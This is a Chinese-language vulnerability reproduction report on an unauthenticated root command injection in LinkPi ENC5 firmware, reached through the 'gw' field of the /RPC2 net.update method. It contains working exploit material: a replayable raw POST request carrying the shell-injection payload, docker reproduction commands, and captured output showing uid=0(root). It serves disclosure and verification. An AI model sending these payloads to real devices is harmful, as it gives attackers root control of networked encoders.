# VULN-appsh-onvif-gw-cmd-injection —— LinkPi ENC5 20260930 `/link/shell/app.sh` 未引用 `$gw` 拼入 `sh -c`（`/RPC2 net.update` 写 gw → `mk_onvif_srvd --ifs $eth` → 启动时 root 命令注入）（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：LinkPi ENC5（HI3531DV100，ARM32），固件 build **20260930**
  （镜像 digest：`sha256:168be64ea80de34a8be325c6cf5fa339a5e261faeb1444d6ea456b2c4bee84b3`）
- 发现来源：本轮自审（`/link/shell/app.sh` + `/RPC2 net.getState` 的 `gw`）
- 漏洞组件：`/link/shell/app.sh` 的 `start_monitor()` → `mk_onvif_srvd()`（68–101 行）
  / `mk_onvif_wsdd()`（103–122 行）→ `start_monitor()` 274 行 `sh -c "$prog" &`
- 根因：
  1. `/RPC2`（nginx 80 端口未认证反代到 127.0.0.1:6002 的 `/link/bin/NetManager`）的
     JSON-RPC 方法 `net.update` 把请求里的 JSON 原样存成 `m_state`（`Worker+0x14`），
     并写 `/link/config/netManager.json`；`net.getState` 原样返回 `result.gw`。
  2. `/link/shell/init.sh` 第 20 行在每次启动时执行 `/link/shell/app.sh start &`。
     `start_monitor()` 在 `/link/bin/onvif/onvif_srvd` 或 `/link/bin/onvif/wsdd`
     **不在运行时**会调用对应 `mk_*` 函数：

         eth=`/link/shell/util/rpcclient.sh -m net.getState http://127.0.0.1:6002/RPC2 \
              | jq -r '.gw // empty'`                                  (app.sh 68-69 / 106-107)
         srvdpath="cd /link/bin/onvif && ./onvif_srvd --ifs $eth --no_fork ..."   (app.sh 95)
         wsddpath="cd /link/bin/onvif && ./wsdd --if_name $eth  --no_fork ..."    (app.sh 117)

     `$eth`（即 JSON-RPC 的 `gw` 字符串）**未加引号**拼进命令字符串，随后
     `sh -c "$prog" &` 重新解析它 → `gw` 里的 shell 元字符被执行：

         gw = eth0 & id > /link/config/<probe>; cat /proc/net/tcp > /link/config/<src>; #

         sh -c "cd /link/bin/onvif && ./onvif_srvd --ifs eth0 & id > ...; cat ...; # --no_fork ..."

     以 root 身份执行（app.sh 由 init 以 root 启动）。
- 触发（全部经 nginx 80 端口、未认证）：
  1. `POST /RPC2` JSON-RPC `net.update`，params[0] 为
     `{"gw":"eth0 & id > /link/config/<probe>; cat /proc/net/tcp > /link/config/<src>; #",
       "interface":{"nmk_<hex>":{"ip":"1.2.3.4"}}}`
     （`interface` 用不存在的网卡名键避开 NetManager 对真实网卡的重配路径）
  2. `net.getState()` 变成攻击者的 `gw`（本轮实测约 1–3 秒异步生效）后，
     `app.sh` 的 `start_monitor()` 下一次评估 `mk_onvif_srvd`/`mk_onvif_wsdd` 时执行注入。
- 可观察现象（本次实测）：
  - 对照 1：`GET /dashboard.php` → 302 `/login.php`
  - 对照 2：触发前 `GET /config/onv_<hex>.txt` → **404**
  - 触发：`POST /RPC2 net.update` → 200 `{"result": true}`；`net.getState` 返回攻击者的 gw
  - 持久化：`GET /config/netManager.json` → 200，含攻击者 gw（JSON 字符串）
  - 读回：`GET /config/onv_<hex>.txt` → **200**，`uid=0(root) gid=0(root) groups=0(root),1001(audio)`
  - 来源：同一注入命令写的 `/proc/net/tcp` 快照中 `:80` 有 `192.168.65.1` 的
    ESTABLISHED 连接（非回环）
  - 对照 3：触发后 `GET /dashboard.php` → 仍 302
- 证据：`evidence/VULN-appsh-onvif-gw-cmd-injection.pcap`（见 §5）、
  `poc/VULN-appsh-onvif-gw-cmd-injection.py`、本报告
- 估计严重度：CWE-78（OS 命令注入）→ root RCE，CVSS 3.1
  `AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H` = **9.8**

## 2. 前置条件与边界（如实记录触发时机）

- 需要的运行状态：
  - `/link/bin/NetManager` 在运行（真实固件 `/link/shell/init.sh` 第 16 行
    `/link/bin/NetManager &`；本实验镜像 `entry.sh` 不启动它，用 docker exec 按 init.sh
    方式启动）。`/RPC2 net.update` 依赖它。
  - **`/link/shell/app.sh start` 的 `start_monitor()` 循环在运行**（`init.sh` 第 20 行
    `/link/shell/app.sh start &`，出厂设备默认运行）。
  - `onvif_srvd` / `wsdd` 处于**未运行**状态（`start_monitor` 只在它们不运行时才重新
    调用 `mk_onvif_srvd`/`mk_onvif_wsdd`；`procExists` 为真则跳过该分支）。
- 真实攻击链的时序：
  1. 攻击者经未认证 `/RPC2 net.update` 写入 `gw`（`net.update` 会把它写进
     `/link/config/netManager.json`，本轮实测 `GET /config/netManager.json` 可读回）；
  2. 设备重启（`init.sh` → `NetManager` → `app.sh start`）→ `start_monitor` 首次评估
     `onvif_srvd`/`wsdd` 时 `onvif_srvd` 还没起来 → `mk_onvif_srvd` 用持久化的 `gw`
     拼出 `sh -c` 命令 → 注入。
     （未认证重启途径：`/link/webflex/link/ctx/system.php` 第 47–49 行
     `systemReboot()` → `exec('/link/shell/reboot.sh > /dev/null 2>&1 &')`，经 relay.php
     未认证可调；本轮未在容器内实测 reboot —— 容器无 CAP_SYS_BOOT。）
  3. 若设备不重启：`onvif_srvd`/`wsdd` 常驻时 `start_monitor` 不会重入该分支；
     需要 onvif_srvd/wsdd 进程退出后才会重新评估。
- 本实验容器内的复现方式（等价于「重启后 init.sh 的启动顺序」）：
  - 干净容器 → docker exec 启动 `NetManager` → 启动一个容器内 watcher：当
    `rpcclient.sh -m net.getState` 返回的 `gw` 含 `;`（即 PoC 的 `net.update` 已生效）
    时，立即以 init.sh 的方式执行 `. /etc/profile; cd /link/shell; sh /link/shell/app.sh start`
    （见 §4）。随后 `start_monitor` 首次评估 `mk_onvif_srvd`/`mk_onvif_wsdd`，触发注入。
  - 容器 PID 1 是 `busybox tail -f /dev/null`，不回收僵尸进程：`onvif_srvd`/`wsdd`
    一旦启动过（即使已死），`ps -eo comm` 仍返回其名，`procExists` 为真，
    `start_monitor` 之后不再重入。**每次复现必须使用全新容器**。
  - 未测：真机上 reboot 的完整时序；`NetManager` 真机 DHCP 成功后是否会用新地址覆盖
    `gw`（容器内 DHCP 失败）。
- 与已交付条目的关系：
  - 与 `VULN-netmanager-rpc-cmd-injection` 共用未认证 `/RPC2 net.update` 入口，但
    **根因与 sink 不同**：那条是 NetManager C++ 侧 `Worker::onNewEvent` 的 `system()`
    字符串拼接（需要 `net.onNewEvent`），本条是 `/link/shell/app.sh` 的 `$eth` 未引用
    （只需 `net.update` + 启动时序）。修 C++ 侧不修本条。
  - 与 `VULN-appsh-rtty-config-cmd-injection` 同属 app.sh `sh -c "$prog"` 的配置值拼接，
    但函数/输入/修复点不同（`mk_onvif_srvd`/`mk_onvif_wsdd` 的 `$eth` vs
    `mk_rtty_monitor` 的单引号字段）。

## 3. 复现环境

- 固件/镜像（本轮 ENC5 实测环境）：
  - 固件 zip sha256 `e6e85c9d25b34d9c07a8b958d239101d6195ae8f689abe4ceb257d446d473295`；
    `rootfs.img` sha256 `20f922bac6463bbb7c995a7cec4604d20a1b7d20ede59b808216fae198ea327f`
  - 镜像 `linkpi-enc5:20260930`，digest
    `sha256:168be64ea80de34a8be325c6cf5fa339a5e261faeb1444d6ea456b2c4bee84b3`
  - `docker run -itdP` 只发布 80/tcp（宿主机随机端口，本轮为 57360）；nginx/1.22.1、PHP/8.0.28
- 本轮改动：**仅实验容器内**启动 vendor `NetManager`、watcher 拉起 `app.sh start`（见 §4），
  镜像未改；`net.update` 会重写容器内 `/link/config/netManager.json`（漏洞自身效果）。

- ENC5 平台差异（与 ENCSH 20260930 逐文件对比，用于本次迁移核验）：
  - 芯片 **HI3531DV100**（`/link/config/hardware.json`：`fac=enc5`、`model=ENC5`；5 路 HDMI 编码器，
    `board.json` 的 `HDMI-A..HDMI-E` 5 个输入）。`/link/webflex` 全部 PHP（499 个文件）、
    `/link/shell/*` 脚本（23 个中 22 个；仅 `link/shell/init/chip.sh` 因芯片不同）、`/usr/nginx/conf/*`、
    `/usr/php/etc/*`、`usr/nginx/sbin/nginx`、`usr/php/sbin/php-fpm` 与 ENCSH 20260930
    **逐字节一致**（sha256 比对无差异）。
  - 二进制差异：`bin/busybox` 同为 BusyBox v1.20.2 但构建日期不同（ENC5 2017-11-24，ENCSH 2018-05-30）；
    `/link/bin/*` 的 vendor daemon（Encoder/NetManager/Logger/OLED/PortCtrl/avahi-daemon/
    dbus-daemon/mqtt/rtc/sls）与 `usr/lib/libLinkBase.so.1.0.0` 等库是 HI3531DV100 对应构建，
    sha256 与 ENCSH 不同；ENCSH 的 `/link/bin/Monitor` 在 ENC5 **不存在**（`app.sh` 的
    `mk_mon_monitor()` 也对 `3531DV100` 排除自动拉起），`/RPC6`→7020 默认无后端；
    ENC5 另带 `link/bin/PTZ`、`link/bin/dl_sdi_fw`（ENCSH 无）。
  - 文件差集：ENC5 新增 `link/config/audio/*`、`link/config/rpc.json`、`etc/openvpn/*`、
    `root/.ssh/*`、`ko/hi3531d_*.ko`、`ko/extdrv/*` 与 `/link/fac/{enc5,enc9,sdi,dsh,enc2}/*`；
    `/link/config` 下与硬件相关的 `board.json`/`hardware.json`/`gpio.json`/`group.json`/`config.json`/
    `videoBuffer.json`/`fac` 内容不同；`/link/config/passwd.json` 与 ENCSH 相同
    （`admin` md5 `21232f29...`、`superadmin` md5 `8136684e...`）。
  - ENC5 固件：`rootfs-enc5-20260930.zip`（75,119,340 字节，HTTP 200，Last-Modified 2026-10-10），
    zip sha256 `e6e85c9d25b34d9c07a8b958d239101d6195ae8f689abe4ceb257d446d473295`；`rootfs.img`（UBI，92,798,976 字节）sha256 `20f922bac6463bbb7c995a7cec4604d20a1b7d20ede59b808216fae198ea327f`；解包出 UBIFS 卷
    `1423782055/ubifs`（`ubireader_extract_files` + `tools/fix_perms.py` 还 inode 权限：
    dirs=311, files=1998, exec=872, links=1557）。
  - 镜像 `linkpi-enc5:20260930` digest `sha256:168be64ea80de34a8be325c6cf5fa339a5e261faeb1444d6ea456b2c4bee84b3`；`docker run -itdP` 只发布 80/tcp。

## 4. 复现步骤（可重跑）

```bash
docker run -itdP --name linkpi_enc5_20260930 linkpi-enc5:20260930
PORT=$(docker port linkpi_enc5_20260930 80/tcp | sed 's/.*://')
# 1) 按 init.sh 先起 NetManager（entry.sh 不启动它）
docker exec -d linkpi_enc5_20260930 sh -c '. /etc/profile; /link/bin/NetManager > /tmp/netmgr.log 2>&1'
# 2) 启动“启动顺序” watcher：一旦 net.getState 的 gw 含 ';'，就按 init.sh 方式起 app.sh start
docker exec -d linkpi_enc5_20260930 sh -c \
  'i=0; while [ $i -lt 600 ]; do gw=$(/link/shell/util/rpcclient.sh -m net.getState http://127.0.0.1:6002/RPC2 2>/dev/null | jq -r ".gw // empty" 2>/dev/null); case "$gw" in *";"*) break;; esac; usleep 200000; i=$((i+1)); done; . /etc/profile; cd /link/shell; sh /link/shell/app.sh start > /tmp/app.log 2>&1'
# 3) 运行 PoC（它发出 net.update；watcher 随后拉起 app.sh start）
bash $KIT/scripts/repro-verify.sh poc/VULN-appsh-onvif-gw-cmd-injection.py \
    --target "http://127.0.0.1:$PORT" --cve VULN-appsh-onvif-gw-cmd-injection \
    --capture-port "$PORT" --iface lo0 --timeout 90 --project . --update-manifest
# 末行 REPRO_VERIFY: PASS
```

PoC 请求序列（每次运行随机 `<probe>`/`<src>` 名；除 §5 注明的 keep-alive 连接外，
每个请求都带 `X-Repro-Nonce`）：

| # | 方法/路径 | 结果 |
|---|---|---|
| 1 | 打开 `Connection: keep-alive` 的 `GET /dashboard.php` 并保持（来源证据） | 302 |
| 2 | `GET /dashboard.php` | 302 `/login.php`（对照） |
| 3 | `GET /config/onv_<hex>.txt` | 404（对照） |
| 4 | `POST /RPC2` `net.update`（params[0] 为含注入 gw 的 state JSON） | 200 `{"result":true}` |
| 5 | `POST /RPC2` `net.getState` 轮询（≤20s） | `result.gw == <注入 gw>`（约 1–3s 后同步） |
| 6 | `GET /config/netManager.json` | 200，含注入的 gw（持久化） |
| 7 | 轮询 `GET /config/onv_<hex>.txt`（每 0.3s，≤30s） | watcher 起 app.sh 后 ≤1s 出现 200，`uid=0(root)` |
| 8 | `GET /config/onv_src_<hex>.txt` | 200，ESTABLISHED `172.17.0.5:80 <- 192.168.65.1:<port>` |
| 9 | `GET /dashboard.php` | 仍 302 |

## 关键步骤 HTTP 报文

以下报文取自本次复现的抓包（抓包文件见 §5）；`Host` 已改为设备占位地址 `192.168.1.20`（原抓包为 `127.0.0.1:<随机端口>`），其余请求行、请求头与 body 均与 PoC 实际发出的字节一致（body 逐字节相同；`X-Repro-Nonce` 为本次运行的 nonce）。可直接粘贴进 Burp Repeater / Proxy 的 Raw 编辑器重放。

### 第 1 步：对照：未登录访问 Web UI

```http
GET /dashboard.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-c3546abaf893f4dda2f37d93
Connection: close
```

**关键响应**：

```http
HTTP/1.1 302 Found
Content-Type: text/html; charset=UTF-8
Set-Cookie: PHPSESSID=d5c7f6859727fcf9604a24ffc97be372; path=/
Location: /login.php
```

### 第 2 步：触发：未认证 `POST /RPC2` `net.update`，`gw` 字段里拼 `; id > /link/config/onv_<hex>.txt`

```http
POST /RPC2 HTTP/1.1
Accept-Encoding: identity
Content-Length: 236
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-c3546abaf893f4dda2f37d93
Connection: close

{"id": 1, "jsonrpc": "2.0", "method": "net.update", "params": ["{\"gw\": \"eth0 & id > /link/config/onv_5f13a68c.txt; cat /proc/net/tcp > /link/config/onv_src_10ba0f6e.txt; #\", \"interface\": {\"nmk_6c1512\": {\"ip\": \"1.2.3.4\"}}}"]}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json

{
    "id": 1,
    "jsonrpc": "2.0",
    "result": true
}
```

### 第 3 步：确认：再取 `net.getState`，回显的 `gw` 已被写成注入串

```http
POST /RPC2 HTTP/1.1
Accept-Encoding: identity
Content-Length: 67
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-c3546abaf893f4dda2f37d93
Connection: close

{"id": 1, "jsonrpc": "2.0", "method": "net.getState", "params": []}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json

{
    "id": 1,
    "jsonrpc": "2.0",
    "result": {
        "gw": "eth0",
        "interface": {
            "erspan0": {
                "dev": "erspan0",
                "dns": "",
                "gw": "",
                "ip": "",
                "ipv6": [
                ],
                "linkup": false,
      …
```

### 第 4 步：读回：`GET /config/onv_<hex>.txt` → `uid=0(root)`

```http
GET /config/onv_5f13a68c.txt HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-c3546abaf893f4dda2f37d93
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: text/plain

uid=0(root) gid=0 groups=0,1001(audio)
```

### 第 5 步：来源：`GET /config/onv_src_<hex>.txt`（注入的 `cat /proc/net/tcp`）

```http
GET /config/onv_src_10ba0f6e.txt HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-c3546abaf893f4dda2f37d93
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: text/plain

  sl  local_address rem_address   st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode
  27: 0B0011AC:0050 0141A8C0:9E82 01 00000000:00000000 00:00000000 00000000     0        0 453426823 1 0000000079c422ad 20 4 31 10 -1
```

## 5. 判定依据（证据）

### 5.1 PCAP

- 文件：`evidence/VULN-appsh-onvif-gw-cmd-injection.pcap`
- 帧数：**222**；sha256：`a1c2b0020e644b1472311ca430ff4fcae196217fc97112b5624a74702bb3b046`
- 本次运行 nonce：`RV-c3546abaf893f4dda2f37d93`（`MANIFEST.json` 同名；PCAP 原始字节含该 `X-Repro-Nonce` 共 **16** 处，证明抓包来自本次 PoC 运行）
- 抓包参数：iface `lo0`，过滤 `tcp port 57360`（宿主发布端口）；时间窗 2026-12-20T02:15:15Z – 2026-12-20T02:15:18Z；状态目录 `~/.cache/vuln-repro-capture/`；`evidence/MAP.tsv` 已登记
- HTTP 请求/响应帧序列（tshark 复核：17 个 HTTP 请求、17 个 HTTP 响应）：
  - 帧 5 `GET /dashboard.php` → 帧 7 (**302**)
  - 帧 13 `GET /dashboard.php` → 帧 15 (**302**)
  - 帧 25 `GET /config/onv_5f13a68c.txt` → 帧 27 (**404**)
  - 帧 38 `POST /RPC2` → 帧 41 (**200**)
  - 帧 52 `POST /RPC2` → 帧 55 (**200**)
  - 帧 66 `POST /RPC2` → 帧 69 (**200**)
  - 帧 80 `POST /RPC2` → 帧 83 (**200**)
  - 帧 95 `POST /RPC2` → 帧 97 (**200**)
  - 帧 109 `POST /RPC2` → 帧 111 (**200**)
  - 帧 122 `POST /RPC2` → 帧 125 (**200**)
  - 帧 137 `POST /RPC2` → 帧 139 (**200**)
  - 帧 151 `POST /RPC2` → 帧 153 (**200**)
  - 帧 163 `GET /config/netManager.json` → 帧 165 (**200**)
  - 帧 175 `GET /config/onv_5f13a68c.txt` → 帧 177 (**404**)
  - 帧 187 `GET /config/onv_5f13a68c.txt` → 帧 189 (**200**)
  - 帧 199 `GET /config/onv_src_10ba0f6e.txt` → 帧 201 (**200**)
  - 帧 215 `GET /dashboard.php` → 帧 217 (**302**)

### 5.2 关键响应（本次抓包）

- 帧 7（stream 0）→ HTTP **302**（空 body）
- 帧 15（stream 1）→ HTTP **302**（空 body）
- 帧 27（stream 2）→ HTTP **404**，body: `<html> <head><title>404 Not Found</title></head> <body> <center><h1>404 Not Found</h1></center> <hr><center>nginx/1.22.1</center> </body> </html>`
- 帧 41（stream 3）→ HTTP **200**，body: `{ "id": 1, "jsonrpc": "2.0", "result": true }`
- 帧 55（stream 4）→ HTTP **200**，body: `{ "id": 1, "jsonrpc": "2.0", "result": { "gw": "eth0", "interface": { "erspan0": { "dev": "erspan0", "dns": "", "gw": "", "ip": "", "ipv6": [ ], "link…`
- 帧 69（stream 5）→ HTTP **200**，body: `{ "id": 1, "jsonrpc": "2.0", "result": { "gw": "eth0", "interface": { "erspan0": { "dev": "erspan0", "dns": "", "gw": "", "ip": "", "ipv6": [ ], "link…`
- 帧 83（stream 6）→ HTTP **200**，body: `{ "id": 1, "jsonrpc": "2.0", "result": { "gw": "eth0", "interface": { "erspan0": { "dev": "erspan0", "dns": "", "gw": "", "ip": "", "ipv6": [ ], "link…`
- 帧 97（stream 7）→ HTTP **200**，body: `{ "id": 1, "jsonrpc": "2.0", "result": { "gw": "eth0", "interface": { "erspan0": { "dev": "erspan0", "dns": "", "gw": "", "ip": "", "ipv6": [ ], "link…`
- 帧 111（stream 8）→ HTTP **200**，body: `{ "id": 1, "jsonrpc": "2.0", "result": { "gw": "eth0", "interface": { "erspan0": { "dev": "erspan0", "dns": "", "gw": "", "ip": "", "ipv6": [ ], "link…`
- 帧 125（stream 9）→ HTTP **200**，body: `{ "id": 1, "jsonrpc": "2.0", "result": { "gw": "eth0", "interface": { "erspan0": { "dev": "erspan0", "dns": "", "gw": "", "ip": "", "ipv6": [ ], "link…`
- 帧 139（stream 10）→ HTTP **200**，body: `{ "id": 1, "jsonrpc": "2.0", "result": { "gw": "eth0", "interface": { "erspan0": { "dev": "erspan0", "dns": "", "gw": "", "ip": "", "ipv6": [ ], "link…`
- 帧 153（stream 11）→ HTTP **200**，body: `{ "id": 1, "jsonrpc": "2.0", "result": { "gw": "eth0 & id > /link/config/onv_5f13a68c.txt; cat /proc/net/tcp > /link/config/onv_src_10ba0f6e.txt; #", …`
- 帧 165（stream 12）→ HTTP **200**，body: `{"gw": "eth0 & id > /link/config/onv_5f13a68c.txt; cat /proc/net/tcp > /link/config/onv_src_10ba0f6e.txt; #", "interface": {"nmk_6c1512": {"ip": "1.2.…`
- 帧 177（stream 13）→ HTTP **404**，body: `<html> <head><title>404 Not Found</title></head> <body> <center><h1>404 Not Found</h1></center> <hr><center>nginx/1.22.1</center> </body> </html>`

### 5.3 判定

- `repro-verify.sh` 动态验证结论：**PASS**（PoC 末行协议行与退出码 0 一致；PCAP 含本次 nonce）。
- PoC 协议行：`REPRO_VERDICT: PASS GET /config/onv_5f13a68c.txt -> 'uid=0(root) gid=0 groups=0,1001(audio)'; container-side source 192.168.65.1`
- 判定依据与对照见 §1、§6；本次运行 full PoC 输出见抓包对应请求（`关键步骤 HTTP 报文` 节）。

## 6. 对照与判定标准

| 步骤 | 输入 | 预期 | 实测 |
|---|---|---|---|
| 对照 1 | `GET /dashboard.php` 无会话 | 302 `/login.php` | 302 |
| 对照 2 | 触发前 `GET /config/<probe>.txt` | 404 | 404 |
| 触发 | `POST /RPC2 net.update` 写 gw | 200 `result=true` | 200 |
| 同步 | `net.getState` 轮询 | `result.gw == <payload>` | 命中 |
| 持久化 | `GET /config/netManager.json` | 200 含 gw | 200 命中 |
| 验证 | `start_monitor` 评估 `mk_onvif_srvd` 后 `GET /config/<probe>.txt` | 200 含 `uid=0(root)` | 200 命中 |
| 来源 | 注入命令写 `/proc/net/tcp` | 非回环 ESTABLISHED :80 | `192.168.65.1` |
| 对照 3 | 触发后 `GET /dashboard.php` | 仍 302 | 302 |

## 7. 本轮其他已测候选

见 `REPORT-VULN-appsh-rtty-config-cmd-injection.md` §7（同一轮审计）：
`ndi.sh`/`ntp.sh`/`cron.sh` 无 `eval`/`sh -c` 不构成注入；`gpio.sh` 的
`eval "\`jget gpio.mux\`"`（写 `hardware.json` → 下次启动 eval）与 `update.sh` 的
`fw_setenv -s /link/config/uboot_env.txt` 为未实测候选；`mk_onvif_srvd` 的 `$srvdname`
（`config.json` 的 `suffix`）与本条同函数同根因；PTZ SSRF、mqtt 6004、未启动服务等
仍未实测。

## 8. 参考

- 固件 `/link/shell/app.sh`（`mk_onvif_srvd` 65–101 行、`mk_onvif_wsdd` 103–122 行、
  `start_monitor` 236–277 行、274 行 `sh -c "$prog" &`）；`/link/shell/init.sh`
  第 16/20 行；`/link/shell/util/rpcclient.sh`
- `/usr/nginx/conf/web.conf`（`location /RPC2 { proxy_pass http://127.0.0.1:6002/RPC; }`、
  `location /config/ { alias /link/config/; }`）
- `/link/bin/NetManager`（`Worker::update` 0x1a824、`Worker::onNewEvent` 0x17fac）、
  `/usr/lib/libLinkBase.so.1.0.0`
- 本报告 §3（镜像/固件环境）、
  `REPORT-VULN-netmanager-rpc-cmd-injection.md`（同入口、不同 sink）、
  `REPORT-VULN-appsh-rtty-config-cmd-injection.md`（同文件另一函数）
